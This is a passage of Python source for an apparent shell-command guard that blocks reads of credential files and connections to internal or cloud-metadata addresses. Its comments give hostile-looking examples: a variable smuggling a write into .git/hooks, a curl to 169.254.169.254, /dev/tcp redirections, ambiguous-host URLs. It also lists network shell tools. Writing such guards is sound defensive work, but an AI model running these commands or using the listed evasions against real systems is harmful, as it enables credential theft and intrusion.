            write._replace(target=posixpath.join(head, pattern), dots=True) for pattern in named
        ]
    if write.joined:
        return []
    return [write._replace(target=_INPUT_TARGET)]


def _path_name(pattern: str) -> list[str]:
    """The name patterns of the paths find's ``-path`` / ``-wholename`` ``pattern`` matches
    (1.3.2): what follows its last ``/``, and, when a wildcard after that ``/`` may stand
    for a ``/`` too (find's ``*``, ``?`` and ``[...]`` do), ``*`` and what follows the last
    wildcard: ``*/.git`` names ``.git``, ``*git`` names ``*git``, ``./.gi*`` names
    ``.gi*``."""
    slash = pattern.rfind("/")
    wild = max(pattern.rfind("*"), pattern.rfind("?"), pattern.rfind("]"))
    names = [pattern[slash + 1 :]]
    if wild > slash:
        names.append("*" + pattern[wild + 1 :])
    return names


def _find_unescaped(pattern: str) -> str:
    """A find name pattern with its backslash escapes undone as find's fnmatch undoes them
    (1.3.2): ``\\.git`` and ``.gi\\t`` match ``.git``; an escaped wildcard stays any one
    character (``?``), which matches the literal too."""
    return re.sub(r"\\(.)", lambda m: "?" if m.group(1) in "*?[]\\" else m.group(1), pattern)


#: Characters a find ``-regex`` matches as themselves, read back from its end (1.3.2).
_REGEX_LITERAL = frozenset(string.ascii_letters + string.digits + "-_~,@%:=")


def _regex_name(regex: str) -> str:
    """The name pattern of the paths find's ``-regex`` matches (1.3.2; it matches the whole
    path): the literal text after its last ``/``, read back from the end (``\\.`` is a
    dot), with ``*`` before it when a special character ends that text first:
    ``.*/\\.git`` names ``.git``, ``.*\\.py`` names ``*.py``."""
    name: list[str] = []
    index = len(regex) - 1
    while index >= 0:
        char = regex[index]
        escaped = index > 0 and regex[index - 1] == "\\"
        if char == "/":
            return "".join(reversed(name))
        if escaped and char in "./-_":
            name.append(char)
            index -= 2
            continue
        if escaped or char not in _REGEX_LITERAL:
            return "*" + "".join(reversed(name))
        name.append(char)
        index -= 1
    return "".join(reversed(name))


_FIND_NAME_TESTS: dict[str, Callable[[str], list[str]]] = {
    **dict.fromkeys(("-name", "-iname"), lambda value: [_find_unescaped(value)]),
    **dict.fromkeys(
        ("-path", "-ipath", "-wholename", "-iwholename"),
        lambda value: _path_name(_find_unescaped(value)),
    ),
    **dict.fromkeys(("-regex", "-iregex"), lambda value: [_regex_name(value)]),
}


#: The names a find action's paths have (:func:`_find_names`): None when its tests name none.
_Named = tuple[str, ...] | None


def _find_names(argv: list[str]) -> dict[tuple[str, ...], _Named]:
    """The name patterns find gives the paths it hands each ``-exec``-style command (1.3.2),
    keyed by the command's words, under each reading of where the commands end
    (:func:`_exec_blocks`): those of the name tests (:data:`_FIND_NAME_TESTS`) in the
    action's own ``-and`` chain, the one before it after the last ``-o`` or ``,`` of its
    group, and in the chains of the groups around it, since a test after the action or in
    another branch does not hold for the paths it gets. A negated test (``!``, ``-not``)
    names nothing and leaves the rest of the chain; a group names what its branches name
    when each does, and any name (``*``) when only some do (``\\( -name x -o -true \\)``).
    None for an action whose chain names nothing (``find . -type f -exec cp {} out/ +``):
    the policy does not read a name it is not given. A pattern of only ``*`` names
    nothing."""
    named: dict[tuple[str, ...], _Named] = {}
    for real in (True, False):
        blocks = _exec_blocks(argv, real) or []
        for start, names in _chain_names(argv, blocks).items():
            end = next(stop for begin, stop in blocks if begin == start)
            key = tuple(argv[start + 1 : end])
            before = named.get(key)
            if names is None:
                named.setdefault(key, None)
            else:
                named[key] = tuple(dict.fromkeys((*(before or ()), *names)))
    return named


def _chain_names(argv: list[str], blocks: list[tuple[int, int]]) -> dict[int, _Named]:
    """For each action of ``blocks``, by where it starts, the names its chain gives
    (:func:`_find_names`). A constraint is a tuple of names, or ``("*",)`` for a group only
    some of whose branches name."""
    ends = dict(blocks)
    # one level per open group: the branches closed so far and the chain now
    levels: list[tuple[list[list[tuple[str, ...]]], list[tuple[str, ...]]]] = [([], [])]
    found: dict[int, _Named] = {}
    negated = False
    index = 1
    while index < len(argv):
        word = argv[index]
        branches, chain = levels[-1]
        if word in ("!", "-not"):
            negated = not negated
            index += 1
            continue
        if word == "(":
            levels.append(([], []))
            levels[-1][0].append([("!",)] if negated else [])  # a negated group: no names
            negated = False
            index += 1
            continue
        if word == ")" and len(levels) > 1:
            closed, last = levels.pop()
            dropped = closed.pop(0) == [("!",)]
            group = [*closed, last]
            named = [any(c != ("*",) for c in branch) for branch in group]
            if not dropped and any(named):
                outer = levels[-1][1]
                if all(named):
                    outer.append(tuple(n for branch in group for c in branch for n in c))
                else:
                    outer.append(("*",))
            index += 1
            continue
        if word in ("-o", "-or", ","):
            branches.append(chain)
            levels[-1] = (branches, [])
            index += 1
            continue
        if index in ends:
            every = [c for _closed, level in levels for c in level]
            names = [n for c in every for n in c if n.strip("*") or n == "*" and c == ("*",)]
            found[index] = tuple(dict.fromkeys(names)) or None
            index = ends[index] + 1
            negated = False
            continue
        taken = _find_values(word)
        if word in _FIND_NAME_TESTS and index + 1 < len(argv) and not negated:
            given = tuple(n for n in _FIND_NAME_TESTS[word](argv[index + 1]) if n.strip("*"))
            if given:
                chain.append(given)
        negated = False
        index += 1 + taken
    return found


def _find_elsewhere(argv: list[str]) -> list[list[str]]:
    """The commands find's ``-execdir`` and ``-okdir`` run, in each reading of where they
    end (:func:`_exec_blocks`): each in the directory of the path it matched, which the
    line does not give (1.3.2)."""
    found: list[list[str]] = []
    for real in (False, True):
        for start, end in _exec_blocks(argv, real) or []:
            if argv[start] in ("-execdir", "-okdir") and argv[start + 1 : end] not in found:
                found.append(argv[start + 1 : end])
    return found


def _operand_values(
    argv: list[str],
    values: Mapping[str, list[str]],
    arrays: AbstractSet[str],
    dollar: AbstractSet[str],
) -> list[list[str]]:
    """``argv`` with each ``$`` word after the program put in with the values the line gives
    it, as one word and split as an unquoted word is (1.3.2: ``X=-t.git/hooks; cp "$X"
    evil`` writes into ``.git/hooks``); none when the line gives no such word a value. At
    most :data:`_MAX_VARIANTS` forms of each; a word with no value stays as written, and
    holds the destination (:func:`_writer_writes`)."""
    choices: list[list[tuple[str, bool]]] = []
    for word in argv[1:]:
        put = [
            form
            for form in (_with_values(word, values, arrays) or [] if word in dollar else [])
            if "$" not in form
        ]
        choices.append([(form, True) for form in put] or [(word, False)])
    if not any(given for forms in choices for _form, given in forms):
        return []
    found: list[list[str]] = []
    for chosen in itertools.islice(itertools.product(*choices), _MAX_VARIANTS):
        found.append([argv[0], *(form for form, _given in chosen)])
        found.append(
            [
                argv[0],
                *(piece for form, given in chosen for piece in (form.split() if given else [form])),
            ]
        )
    return found


def _program_values(
    argv: list[str], values: Mapping[str, list[str]], arrays: AbstractSet[str]
) -> list[list[str]]:
    """``argv`` with a ``$`` program word replaced by each value the line gives it, split as
    an unquoted word is (1.3.2: ``X=cp; cd .git/hooks && $X a pre-commit`` writes through
    ``cp``, here, where the line's directory is known)."""
    if not argv or "$" not in argv[0]:
        return []
    forms = _with_values(argv[0], values, arrays) or []
    return [form.split() + argv[1:] for form in forms if "$" not in form and form.split()]


def _pattern_operand(words: list[str], letters: frozenset[str], longs: frozenset[str]) -> set[int]:
    """The index of a grep's pattern operand: its first operand, when every option it is
    given, before or after the operands (both greps read options anywhere), is a flag they
    both read as one. Anything else (``-e``, ``-f``, a value option) leaves none: with
    ``rg FILE -e .`` the first operand is a file."""
    pattern: int | None = None
    ended = False
    for index, word in enumerate(words):
        if ended or not word.startswith("-") or word == "-":
            pattern = index if pattern is None else pattern
        elif word == "--":
            ended = True
        elif word.startswith("--"):
            if word not in longs:
                return set()
        elif not all(letter in letters for letter in word[1:]):
            return set()
    return set() if pattern is None else {pattern}


#: A directory change the check cannot place: ``popd``, zsh's two-operand ``cd OLD NEW``.
_UNPLACED = "$"
#: Words that run the builtin after them (``builtin cd``, ``command cd``).
_BUILTIN_PREFIXES = frozenset({"builtin", "command", "exec", "noglob", "nocorrect", "-"})


def _directory_changes(argv: list[str]) -> tuple[bool, list[str]]:
    """Whether one command moves the line (``cd`` / ``pushd``, after ``builtin`` or
    ``command`` too), and the directories it moves to or runs in: ``cd`` / ``pushd`` (``~``
    with no operand, ``-`` for the last one; :data:`_UNPLACED` for ``popd`` and for zsh's
    ``cd OLD NEW``), and ``-C`` / ``--directory`` / ``--chdir`` of git, tar, make and env,
    sudo's ``-D`` / ``--chdir``."""
    while len(argv) > 1 and _program(argv[0]) in _BUILTIN_PREFIXES:
        argv = argv[1:]
        while len(argv) > 1 and argv[0].startswith("-") and argv[0] != "-":
            argv = argv[1:]
    program = _program(argv[0])
    words = argv[1:]
    if program == "popd":
        return True, [_UNPLACED]
    if program in ("cd", "pushd"):
        operands = [word for word in words if not word.startswith("-") or word == "-"]
        if len(operands) > 1:
            return True, [_UNPLACED]
        return True, [operands[0]] if operands else ["~"]
    letter = {"git": "C", "tar": "C", "gtar": "C", "bsdtar": "C", "make": "C", "gmake": "C"}
    letter |= {"env": "C", "sudo": "D"}
    if program not in letter:
        return False, []
    found: list[str] = []
    for index, word in enumerate(words):
        name, eq, value = word.partition("=")
        if name in ("--directory", "--chdir"):
            following = words[index + 1] if index + 1 < len(words) else ""
            found.append(value if eq else following)
        elif word.startswith("-") and not word.startswith("--") and letter[program] in word:
            rest = word[word.index(letter[program]) + 1 :]
            found.append(rest or (words[index + 1] if index + 1 < len(words) else ""))
    return False, [d for d in found if d and not d.startswith("-")]


class _Directories(list[str]):
    """The directories :func:`_working_directories` followed, and whether a change it could
    not follow means a relative path may sit somewhere else too (1.2.1: until then that
    case returned None and dropped the directories already known, so a relative read under
    one of them was held, not refused)."""

    undecided: bool = False


def _working_directories(walk: _Walk) -> _Directories:
    """Every directory a relative path in the line may be relative to, besides the one it
    started in, followed through each change in walk order, with the values the line gives
    ``HOME``, ``OLDPWD`` (``cd -``) and ``CDPATH`` put in. ``undecided`` when a change is
    decided only when the line runs (``cd "$DIR"``, ``cd -`` with no ``OLDPWD`` here) or
    past :data:`_MAX_DIRECTORIES`: relative paths are then held, after they meet every
    directory that is known."""
    found = _Directories()
    found.undecided = _follow_directories(walk, found)
    return found


def _follow_directories(walk: _Walk, out: list[str]) -> bool:
    """Fill ``out`` as :func:`_working_directories` says; True when a change was undecided."""
    possible: set[str] = {""}
    undecided = False

    def done() -> bool:
        out[:] = sorted(possible - {""})
        return undecided

    if {"CDPATH", "cdpath"} & walk.arrays:
        return True
    cdpath = [
        part
        for name in ("CDPATH", "cdpath")  # zsh's cdpath array is tied to CDPATH
        for value in walk.values.get(name, ())
        for part in value.split(":")
        if part
    ]
    if any("$" in part or _EXPANDING & set(part) for part in cdpath):
        return True
    for argv, at in zip(walk.raw, walk.raw_at, strict=True):
        # A cd in text a shell runs that the walk does not follow (`eval cd /x`,
        # `time sh -c 'cd /x; ...'`): its reads are read here, so where it goes is unknown.
        if any(_program(word) in ("cd", "pushd", "popd") for word in _shell_text_words(argv)):
            undecided = True
            continue
        moves, changes = _directory_changes(argv)
        for target in changes:
            if target == "-":
                given = walk.values.get("OLDPWD", ()) if walk.sure_of("OLDPWD", at) else ()
                targets = list(given) or ["-"]
            else:
                given_forms = _with_values(target, walk.values, walk.arrays)
                if given_forms is None:
                    undecided = True
                    continue
                targets = given_forms
                if len(targets) > 1 and "$" in target and not _unknown_value(target, walk, at):
                    targets = targets[1:]  # the line surely gives it a value: read that
            for place in targets:
                if (
                    place == "-"
                    or "$" in place
                    or _EXPANDING & set(place)
                    or place[:2]
                    in (
                        "~+",
                        "~-",
                    )
                ):
                    undecided = True
                    continue
                bases = ["", *cdpath] if moves and not place.startswith(("/", "~")) else [""]
                possible |= {
                    place
                    if place.startswith(("/", "~")) or not (here or base)
                    else f"{base or here}/{place}"
                    for here in possible
                    for base in bases
                }
            if len(possible) > _MAX_DIRECTORIES + 1:
                out[:] = []  # more places than the check follows: held, as before
                return True
    return done()


def _brace_expansions(word: str) -> list[str] | None:
    """``word`` with its brace expansions made as bash makes them (``{a,b}``, ``{1..3}``,
    ``{a..c}``), the word itself among them; None past :data:`_MAX_EXPANSIONS`."""
    done: list[str] = []
    work = [word]
    while work:
        text = work.pop()
        found = _first_brace(text)
        if found is None:
            done.append(text)
        else:
            start, end, alternatives = found
            work += [text[:start] + alternative + text[end + 1 :] for alternative in alternatives]
        if len(done) + len(work) > _MAX_EXPANSIONS:
            return None
    return [word, *done]


_SEQUENCE = re.compile(r"(-?\d+|[^\d.])\.\.(-?\d+|[^\d.])(?:\.\.(-?\d+))?", re.ASCII)


def _first_brace(text: str) -> tuple[int, int, list[str]] | None:
    """The first brace group bash expands in ``text``: its span and its alternatives. Read
    in one pass: a ``{`` that never closes is text, and the groups after it still expand."""
    open_groups: list[tuple[int, list[int]]] = []
    groups: list[tuple[int, int, list[int]]] = []
    for index, char in enumerate(text):
        if char == "{":
            open_groups.append((index, []))
        elif char == "}" and open_groups:
            start, commas = open_groups.pop()
            groups.append((start, index, commas))
        elif char == "," and open_groups:
            open_groups[-1][1].append(index)
    for start, end, commas in sorted(groups):
        if start and text[start - 1] == "$":
            continue  # ${...} is a parameter, not a brace expansion
        if commas:
            bounds = [start, *commas, end]
            return start, end, [text[a + 1 : b] for a, b in itertools.pairwise(bounds)]
        sequence = _sequence(text[start + 1 : end])
        if sequence is not None:
            return start, end, sequence
    return None


def _ascii_digits(text: str) -> bool:
    """Whether ``text`` is ASCII digits only: ``'²'.isdigit()`` is True, and ``int`` refuses it."""
    return text.isascii() and text.isdigit()


def _sequence(body: str) -> list[str] | None:
    """A ``{x..y[..step]}`` body's members, at most :data:`_MAX_EXPANSIONS` + 1."""
    match = _SEQUENCE.fullmatch(body)
    if match is None:
        return None
    first, last, step_text = match.groups()
    if max(len(first), len(last), len(step_text or "")) > 18:
        return [""] * (_MAX_EXPANSIONS + 1)  # bash would make more than the check follows
    step = abs(int(step_text)) if step_text else 1
    step = step or 1
    numeric = _ascii_digits(first.lstrip("-")) and _ascii_digits(last.lstrip("-"))
    if not numeric and (
        len(first) != 1 or len(last) != 1 or _ascii_digits(first) or _ascii_digits(last)
    ):
        return None
    low, high = (int(first), int(last)) if numeric else (ord(first), ord(last))
    span = range(low, high + 1, step) if low <= high else range(low, high - 1, -step)
    return [str(n) if numeric else chr(n) for n in itertools.islice(span, _MAX_EXPANSIONS + 1)]


# Whether a glob the shell expands can name a path a ``read_deny`` glob matches: the two
# patterns' languages intersect. The shell's ``*``, ``?`` and ``[...]`` never match ``/``, nor
# a leading ``.`` of a name unless the pattern writes the dot itself (bash, zsh, dash and sh
# on this box: ``*.env`` does not list ``.env``); a deny glob's ``*`` crosses ``/`` as
# :mod:`fnmatch`'s does. Read with a product of the two patterns: states are pairs of
# positions, so the cost is the product of their lengths.

_MAX_CODE = 0x10FFFF
_Chars = tuple[tuple[int, int], ...]
_EVERY: _Chars = ((0, _MAX_CODE),)


@dataclass(frozen=True)
class _GlobToken:
    """``*`` (``star``), or one character from ``chars``."""

    star: bool
    chars: _Chars = ()
    slash: bool = False  # a literal ``/``


def _without(chars: _Chars, *points: str) -> _Chars:
    """``chars`` less each of ``points``."""
    out = list(chars)
    for point in points:
        code = ord(point)
        out = [
            piece
            for low, high in out
            for piece in ((low, min(high, code - 1)), (max(low, code + 1), high))
            if piece[0] <= piece[1]
        ]
    return tuple(out)


def _meet(left: _Chars, right: _Chars) -> _Chars:
    return tuple(
        (max(a, c), min(b, d)) for a, b in left for c, d in right if max(a, c) <= min(b, d)
    )


def _glob_tokens(pattern: str, *, shell_syntax: bool) -> list[_GlobToken]:
    """``pattern`` as tokens; ``shell_syntax`` reads ``[^...]`` as negated and keeps ``/`` out of
    every wildcard, as a shell's file name expansion does."""
    tokens: list[_GlobToken] = []
    index = 0
    wild = _without(_EVERY, "/") if shell_syntax else _EVERY
    last_close = pattern.rfind("]")  # a `[` with no `]` after it is a character
    while index < len(pattern):
        char = pattern[index]
        if char == "*":
            if not (tokens and tokens[-1].star):
                tokens.append(_GlobToken(True, wild))
            index += 1
        elif char == "?":
            tokens.append(_GlobToken(False, wild))
            index += 1
        elif (
            char == "["
            and index + 1 < last_close
            and (bracket := _bracket(pattern, index, shell_syntax=shell_syntax)) is not None
        ):
            chars, index = bracket
            tokens.append(_GlobToken(False, _meet(chars, wild)))
        else:
            tokens.append(_GlobToken(False, ((ord(char), ord(char)),), slash=char == "/"))
            index += 1
    return tokens


def _bracket(pattern: str, start: int, *, shell_syntax: bool) -> tuple[_Chars, int] | None:
    """The characters ``[...]`` at ``start`` matches, and the index after it; None when it
    does not close (then ``[`` is a character)."""
    index = start + 1
    negated = index < len(pattern) and (
        pattern[index] == "!" or (shell_syntax and pattern[index] == "^")
    )
    index += negated
    first = index
    ranges: list[tuple[int, int]] = []
    while index < len(pattern) and (pattern[index] != "]" or index == first):
        if pattern.startswith(("[:", "[=", "[."), index):
            # A class ([:alpha:]), an equivalence class or a collating symbol: read as any
            # character, which is never less than it matches.
            close = pattern.find(pattern[index + 1] + "]", index + 2)
            if close != -1:
                ranges.append((0, _MAX_CODE))
                index = close + 2
                continue
        low = ord(pattern[index])
        if index + 2 < len(pattern) and pattern[index + 1] == "-" and pattern[index + 2] != "]":
            high = ord(pattern[index + 2])
            if low <= high:
                ranges.append((low, high))
            index += 3
        else:
            ranges.append((low, low))
            index += 1
    if index >= len(pattern):
        return None
    if not negated:
        return tuple(ranges), index + 1
    out: _Chars = _EVERY
    for low, high in ranges:
        out = tuple(
            piece
            for a, b in out
            for piece in ((a, min(b, low - 1)), (max(a, high + 1), b))
            if piece[0] <= piece[1]
        )
    return out, index + 1


def _globs_meet(shell_glob: str, deny_glob: str, *, dots: bool = False) -> bool:
    """Whether some path matches both ``shell_glob`` (expanded by a shell) and
    ``deny_glob`` (an :mod:`fnmatch` glob). ``dots``: the shell's wildcards match a leading
    dot (bash's ``dotglob``, a ``GLOBIGNORE``, zsh's ``GLOB_DOTS``)."""
    word = _glob_tokens(shell_glob, shell_syntax=True)
    deny = _glob_tokens(deny_glob, shell_syntax=False)
    # Whether each word token's name starts with a wildcard: then its first character is
    # never a dot.
    led: list[bool] = []
    leading = True
    for position, token in enumerate(word):
        if position == 0 or word[position - 1].slash:
            literal = len(token.chars) == 1 and token.chars[0][0] == token.chars[0][1]
            leading = token.star or not literal
        led.append(leading)
    seen: set[tuple[int, int, bool]] = set()
    stack = [(0, 0, True)]
    while stack:
        state = stack.pop()
        if state in seen:
            continue
        seen.add(state)
        i, j, fresh = state
        if i == len(deny) and j == len(word):
            return True
        if i < len(deny) and deny[i].star:
            stack.append((i + 1, j, fresh))
        if j < len(word) and word[j].star:
            stack.append((i, j + 1, fresh))
        if i < len(deny) and j < len(word):
            chars = _meet(deny[i].chars, word[j].chars)
            if fresh and led[j] and not dots:
                chars = _without(chars, ".")
            if chars:
                stack.append(
                    (i if deny[i].star else i + 1, j if word[j].star else j + 1, word[j].slash)
                )
    return False


def _holding_directories(read_deny: Iterable[str]) -> tuple[str, ...]:
    """The directories that hold a ``read_deny`` path, lower-cased: each literal leading part
    of an entry (``.claude`` of ``.claude/settings.json``, ``.config`` and ``.config/gh`` of
    ``.config/gh/hosts.yml``, ``/etc`` of ``/etc/shadow``). A reader given one (``rg key
    ~/.claude``) reads the file below it. A part after a wildcard is not one: ``/proc/*`` would
    name ``/proc/cpuinfo`` too."""
    holders: dict[str, None] = {}
    for glob in read_deny:
        parts = glob.casefold().removeprefix("*/").split("/")
        for count in range(1, len(parts)):
            prefix = "/".join(parts[:count])
            if _EXPANDING & set(prefix):
                break
            if prefix not in ("", "~"):
                holders[prefix] = None
    return tuple(holders)


#: A pattern that matches nothing.
_NOTHING = re.compile(r"(?!)")


def _one_pattern(globs: Iterable[str]) -> re.Pattern[str]:
    """The :mod:`fnmatch` ``globs`` as one pattern, matched in one call (case as given)."""
    parts = [f"(?:{fnmatch.translate(glob)})" for glob in globs]
    return re.compile("|".join(parts)) if parts else _NOTHING


def _open_ended(shell_glob: str) -> bool:
    """Whether ``shell_glob`` ends in a ``*`` (``docs/*``, ``src/foo*``, ``config/*.e*``):
    any name could end in a suffix-only entry's text there (``docs/x.env``), and refusing
    every ``cat docs/*`` would refuse ordinary work. :func:`_suffix_meets` reads it."""
    return shell_glob.endswith("*") and not shell_glob.endswith("\\*")


def _suffix_meets(shell_glob: str, deny_glob: str, dots: bool) -> bool:
    """Whether an open-ended ``shell_glob`` meets a suffix-only ``deny_glob`` (``*.env``)
    with its trailing ``*`` making less than the whole suffix: ``config/*.e*`` can end in
    ``.e`` + ``nv`` and meets ``*.env``; ``docs/*``, ``src/foo*`` and ``-*25519*`` cannot
    unless the ``*`` makes all of ``.env``, and do not."""
    head = shell_glob.rstrip("*")
    tail = len(deny_glob.rpartition("*")[2])
    return any(_globs_meet(head + "?" * count, deny_glob, dots=dots) for count in range(tail))


def _names_by_suffix(glob: str) -> bool:
    """Whether ``glob``'s last component is ``*`` and a fixed suffix (``*.pem``)."""
    name = glob.rpartition("/")[2]
    return len(name) > 1 and name[0] == "*" and not _EXPANDING & set(name[1:])


def _glob_within(shell_glob: str, allow_glob: str) -> bool:
    """Whether every path ``shell_glob`` expands to matches ``allow_glob``: its directory is
    written out and matches, and its name ends in the text the allow glob's last ``*`` is
    followed by (``~/.ssh/*.pub`` within ``*/.ssh/*.pub``)."""
    directory, slash, name = shell_glob.rpartition("/")
    if _EXPANDING & set(directory):
        return False
    _, star, tail = allow_glob.rpartition("*")
    if not star or "/" in tail or _EXPANDING & set(tail) or not name.endswith(tail):
        return False
    if _EXPANDING & set(name[len(name) - len(tail) :]):
        return False
    return fnmatch.fnmatchcase(f"{directory}{slash}x{tail}", allow_glob)


# --------------------------------------------------------------- URLs in a command (0.21.0)

# ``curl -s http://169.254.169.254/latest/meta-data/instance-id`` was asked about, never
# refused: the endpoint policy reads a tool's url argument, not the words of a shell command.
# Every ``scheme://host`` in every word is now read for its host, and a network client's
# words for a bare host (curl and wget take ``169.254.169.254/latest``, nc and telnet
# ``host port``, socat ``TCP:host:port``, curl ``--resolve name:443:addr``), each judged by
# the address predicate ``SSRFEgressGuard`` uses (``_blocked_reason``, every encoding it
# decodes). A host name is not looked up: the cloud-metadata names and ``localhost`` are
# refused by name, any other name passes this check (the fetch tool's own SSRF guard
# resolves it).

#: Programs whose words name a host to connect to without a scheme.
_NETWORK_CLIENTS = frozenset(
    {"curl", "wget", "wget2", "http", "https", "xh", "xhs", "httpie", "aria2c", "curlie"}
    | {"nc", "ncat", "netcat", "telnet", "socat", "ztcp", "gnutls-cli", "websocat", "wscat"}
    | {"lynx", "w3m", "links", "elinks", "ftp", "lftp", "tftp", "grpcurl"}
)


def _client(word: str) -> str | None:
    """The network client ``word`` names: its file name, or that name before a ``.``
    suffix (Debian's ``nc.openbsd``, WSL's ``curl.exe``); None for any other word."""
    name = posixpath.basename(word)
    for form in (name, name.partition(".")[0]):
        if form in _NETWORK_CLIENTS:
            return form
    return None


#: Variables that point a network client at a configuration file, which may name the URL
#: (``CURL_HOME`` and ``HOME`` for ``.curlrc``, ``WGETRC``): set in the line, the hosts it
#: connects to are not known.
_CLIENT_CONFIG_VARIABLES = frozenset({"CURL_HOME", "WGETRC", "XDG_CONFIG_HOME", "HOME"})
#: Options of those clients whose value is a number, so ``curl -m 0.5`` is not read as the
#: address 0.0.0.5 (``curl --help all`` 8.7, ``wget --help`` 1.24).
_NUMERIC_OPTIONS: dict[str, frozenset[str]] = {
    "curl": frozenset(
        _words(
            "-m --max-time --connect-timeout --expect100-timeout --happy-eyeballs-timeout-ms "
            "--keepalive-time --limit-rate --local-port --max-filesize --max-redirs "
            "--parallel-max -r --range --retry --retry-delay --retry-max-time -Y --speed-limit "
            "-y --speed-time -C --continue-at"
        )
    ),
    "wget": frozenset(
        _words(
            "-T --timeout --dns-timeout --connect-timeout --read-timeout -t --tries -w --wait "
            "--waitretry -Q --quota --limit-rate --cut-dirs --warc-max-size -l --level"
        )
    ),
}
#: Where a URL's authority ends. Every ``://`` starts one, whatever comes before it, so the
#: scan is one pass.
_AUTHORITY_END = re.compile(r"[/?#\s]")
#: bash's network redirections: ``< /dev/tcp/HOST/PORT`` opens a connection.
_BASH_NET = re.compile(r"/dev/(?:tcp|udp)/([^/]+)/", re.IGNORECASE)
#: Full stops IDNA maps to ``.`` (ideographic, fullwidth, halfwidth): one table with
#: ``SafeURL`` and ``EndpointPolicy`` (``_url_host.DOTS``, 1.2.0).
_DOTS = DOTS
_UNREADABLE_HOST = "unreadable"
_HOST_LABELS: dict[SSRFEgressVerdict, str] = {
    SSRFEgressVerdict.DENY_METADATA: "cloud-metadata",
    SSRFEgressVerdict.DENY_LOOPBACK: "loopback",
    SSRFEgressVerdict.DENY_LINK_LOCAL: "link-local",
    SSRFEgressVerdict.DENY_UNSPECIFIED: "unspecified",
    SSRFEgressVerdict.DENY_IPV6_INTERNAL: "internal IPv6",
    SSRFEgressVerdict.DENY_PRIVATE: "private",
    SSRFEgressVerdict.DENY_SHARED_ADDRESS: "shared (carrier-grade NAT)",
    SSRFEgressVerdict.DENY_MULTICAST: "multicast",
    SSRFEgressVerdict.DENY_RESERVED: "reserved",
}


#: A web scheme followed by one ``/`` or ``\\`` only (``http:/169.254.169.254``).
_ONE_SLASH = re.compile(r"(?:https?|wss?|ftps?):[/\\](?![/\\])", re.IGNORECASE)


def _all(needle: str, text: str) -> list[int]:
    """Every index ``needle`` starts at in ``text``, left to right, none overlapping."""
    found: list[int] = []
    at = text.find(needle)
    while at != -1:
        found.append(at)
        at = text.find(needle, at + len(needle))
    return found


def _url_hosts(word: str) -> list[str]:
    """The host after each ``://`` in ``word`` (any scheme): the authority up to ``/``, ``?``,
    ``#`` or whitespace, after its ``@``, less its port. An authority with a ``\\``
    (``http://169.254.169.254\\@example.com/``, read two ways) or two ``@`` is
    :data:`_UNREADABLE_HOST`."""
    hosts: list[str] = []
    starts = [at + 3 for at in _all("://", word)]
    # `http:/host` and `http:\\host`: curl, and git through it, take a web URL with one slash
    starts += [match.end() for match in _ONE_SLASH.finditer(word)]
    for start in sorted(starts):
        while start < len(word) and word[start] in "/\\":
            start += 1  # curl takes `http:///host`: an empty authority is skipped
        end_match = _AUTHORITY_END.search(word, start)
        authority = word[start : end_match.start() if end_match else len(word)]
        if not authority and not word[: max(0, start - 1)].lower().rstrip("/:\\").endswith("file"):
            hosts.append(_UNREADABLE_HOST)  # `http://` with no host: curl reads it two ways
            continue
        if "\\" in authority or authority.count("@") > 1:
            # read two ways: `http://169.254.169.254\\@example.com/`, and with two `@`
            # one parser takes the host after the first, another after the last
            hosts.append(_UNREADABLE_HOST)
            continue
        hostport = authority.rpartition("@")[2]
        if hostport.startswith("["):
            hosts.append(hostport[: hostport.find("]") + 1] if "]" in hostport else hostport)
        else:
            host, colon, port = hostport.rpartition(":")
            hosts.append(host if colon and (port.isdigit() or not port) else hostport)
    return hosts


#: URL schemes a network client takes with or without slashes (``http:169.254.169.254``,
#: ``http:/x``, ``http:\\x``): after one of these, every leading ``/`` and ``\`` is dropped.
_CLIENT_SCHEME = re.compile(
    r"^(?:https?|wss?|ftps?|gopher|dict|ldaps?|tftp|telnet|smb|smbs|rtsp|mqtt|imaps?|pop3s?"
    r"|smtps?|scp|sftp|file|socks4a?|socks5h?):",
    re.IGNORECASE,
)


def _bare_hosts(word: str) -> list[str]:
    """What a network client may read as a host in ``word`` with no ``://``: ``host``,
    ``host:port``, ``host/path``, ``user@host``, ``[v6]``, ``//host``, a scheme with any
    number of slashes or backslashes (``http:/host``, ``http:host``), a proxy setting's
    value (``http_proxy=host:3128``; any other ``NAME=value`` is data), and each part of a colon list (``TCP:host:port``,
    ``name:443:addr``). Only a host-shaped part counts: dotted, IPv6, a metadata name or
    ``localhost``, ``0``, or a number that is an address (``2852039166``, ``0x``, one with a
    port or a path), so a plain number (``--retry 5``, a port) is not read as one."""
    text = word.strip()
    if "=" in text:
        name, _, value = text.partition("=")
        if not name.strip().lower().endswith("proxy"):
            return []  # `-d ip=10.0.0.5` is data; only a proxy setting names a host
        text = value.strip()  # wgetrc reads `http_proxy = host` too
    if not text or any(char.isspace() for char in text) or "://" in text:
        return []
    text = _CLIENT_SCHEME.sub("", text, count=1).lstrip("/\\")
    text = text.rpartition("@")[2]
    if text.startswith("["):
        return [text[: text.find("]") + 1] if "]" in text else text]
    head = re.split(r"[/\\?#]", text, maxsplit=1)[0]
    pathed = len(head) < len(text)
    parts = head.split(":")
    out = [head] if len(parts) > 2 else []
    for index, part in enumerate(parts):
        port = index + 1 < len(parts) and _ascii_digits(parts[index + 1])
        low = part.lower().rstrip(".")
        named = low in _METADATA_HOSTNAMES or low == "localhost" or low.endswith(".localhost")
        numbered = _ascii_digits(low) and (
            low == "0" or port or pathed or len(low) > 8 or int(low) >= 1 << 24
        )
        if named or numbered or "." in low or low.startswith("0x"):
            out.append(part)
    return out


def _globs_url(host: str) -> bool:
    """Whether curl's own URL globbing (``{a,b}``, ``[1-9]``) can change ``host``: a brace,
    or a bracket outside an IPv6 literal (``[::1]``). ``-g`` turns it off, which this does
    not read."""
    if set(host) & set("{}"):
        return True
    inner = host[1:-1] if host.startswith("[") and host.endswith("]") else host
    return bool(set(inner) & set("[]"))


def _host_finding(host: str, allowed: frozenset[str]) -> str | None:
    """The kind of internal address ``host`` names (``cloud-metadata``, ``loopback``,
    ``private``...), :data:`_UNREADABLE_HOST` when a form of it cannot be read (a NUL, a
    lone surrogate), or None. Read as written, percent-decoded and NFKC-folded (an IDNA
    client maps ``①⑥⑨`` to ``169``), with any trailing dots and an IPv6 zone dropped. A form
    in ``allowed``, or whose address is, is admitted."""
    try:
        decoded = unquote(host)
        forms = {host, decoded, unicodedata.normalize("NFKC", decoded).translate(_DOTS)}
        for form in forms:
            if "\x00" in form or any("\ud800" <= char <= "\udfff" for char in form):
                # (1.2.1) a lone surrogate too, the literal reader no longer raising on
